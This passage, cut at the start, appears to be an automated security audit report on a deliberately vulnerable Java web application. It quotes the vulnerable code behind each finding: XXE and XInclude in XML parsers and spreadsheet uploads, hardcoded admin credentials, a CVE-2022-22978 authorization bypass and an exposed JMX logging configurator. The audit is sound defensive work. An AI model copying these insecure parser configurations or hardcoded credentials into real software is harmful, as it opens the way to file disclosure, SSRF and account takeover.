                for (int j = 0; j < child.getLength(); j++) {
                    Node node = child.item(j);
                    buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
                }
            }
            return buf.toString();
```
- **Explanation**: The endpoint parses attacker-controlled XML with a default `DocumentBuilder` and then returns the parsed node text content directly to the client. If an attacker places an external entity reference inside a node value, the parser expands it and the response reflects the external content, enabling direct arbitrary file read and SSRF.

### [HIGH] XInclude Injection / External File Inclusion via DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml
```
- **Explanation**: The parser is configured with `setXIncludeAware(true)` and parses attacker-controlled XML. XInclude elements such as `<xi:include>` can be used to include local files or remote URLs, leading to file disclosure, SSRF, or denial of service. The included content is processed by the parser and logged by the helper method.

### [HIGH] XInclude Injection Still Enabled in "Secure" DocumentBuilder Endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
            dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
            dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);

            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml
```
- **Explanation**: Although DTD-based external entity resolution is disabled, `setXIncludeAware(true)` remains enabled. The `disallow-doctype-decl` and external-entity features do not disable XInclude processing. An attacker can still use `<xi:include>` elements to read local files or trigger SSRF requests.

### [HIGH] XML External Entity Injection via SAXParser XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser saxParser = spf.newSAXParser();
            XMLReader xmlReader = saxParser.getXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The endpoint obtains an `XMLReader` from a default `SAXParser` and parses attacker-controlled XML without disabling DTDs or external entities. This permits XXE-based file disclosure, SSRF, or denial-of-service attacks.

### [HIGH] XML External Entity Injection via dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
            String body = WebUtils.getRequestBody(req);
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses attacker-controlled XML using the default dom4j parser configuration. In vulnerable dom4j versions, external entity resolution is not disabled by default, allowing an attacker to submit XML with external entities to read local files or perform SSRF. The code does not configure the parser to disallow DTDs or external entities.

### [CRITICAL] XML External Entity Injection via Spring Data XMLBeam Projection
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```
        @PostMapping(value = "/xmlbeam/vuln")
        HttpEntity<String> post(@RequestBody UserPayload user) {
            try {
                logger.info(user.toString());
                return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
            }catch (Exception e){
                e.printStackTrace();
                return ResponseEntity.ok("error");
            }
        }

        /**
         * The projection interface using XPath and JSON Path expression to selectively pick elements from the payload.
         */
        @ProjectedPayload
        public interface UserPayload {
            @XBRead("//userName")
            String getUserName();
        }
```
- **Explanation**: The endpoint binds the request body to an XMLBeam projection interface. When an XML payload is supplied, XMLBeam parses it and evaluates `@XBRead("//userName")`. If the `userName` element contains an external entity reference, the entity can be expanded and returned in the response via `user.getUserName()`, enabling reflected XXE and arbitrary file disclosure or SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### [CRITICAL] XML External Entity (XXE) via OOXML Upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application accepts an untrusted uploaded `.xlsx` file and parses it directly with Apache POI’s `XSSFWorkbook`. OOXML files contain XML parts; if the POI version is vulnerable or XML external entity resolution is enabled, an attacker can upload a crafted workbook containing an external entity declaration. This can lead to arbitrary file disclosure, server-side request forgery (SSRF), port scanning, and denial of service through entity expansion.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### [HIGH] XML External Entity (XXE) Injection via xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint accepts an uploaded `.xlsx` file and parses it using `StreamingReader.builder().open(file.getInputStream())`. The `xlsx-streamer` library version used here is vulnerable to XML External Entity (XXE) injection when processing malformed XLSX files. An attacker can upload a crafted XLSX file containing malicious XML external entities inside the workbook XML parts. This can allow the attacker to read local files from the server, perform Server-Side Request Forgery (SSRF) against internal services, or cause denial of service through entity expansion.

## src/main/java/org/joychou/security/WebSecurityConfig.java



### [CRITICAL] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application contains hardcoded usernames and passwords, including an administrative account (`admin` / `admin123`). If this configuration is deployed, an attacker can authenticate directly using these credentials, bypass authentication, access protected resources, and potentially gain administrative privileges.

### [HIGH] Authorization bypass via RegexRequestMatcher denyAll (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
                .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: This uses the vulnerable `RegexRequestMatcher` pattern associated with CVE-2022-22978. In affected Spring Security versions, crafted requests containing encoded slashes can cause the matcher to fail to match the deny rule while Spring MVC still routes the request to `/black_path`. The denyAll rule is skipped, and the request falls through to `anyRequest().authenticated()`, allowing an authenticated user to access endpoints that were intended to be forbidden.

## src/main/resources/logback-online.xml



### [MEDIUM] Insecure Configuration: JMX Logging Configurator Enabled
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers a Logback JMX MBean that allows the logging configuration to be changed at runtime. If JMX access is exposed to an attacker (for example through an unauthenticated remote JMX interface), the attacker can invoke operations such as reconfiguration or appender changes. This can be used to disable or tamper with audit logs, cause denial of service through excessive logging or appender loading, and in some environments may enable further abuse via attacker-controlled configuration or class loading.
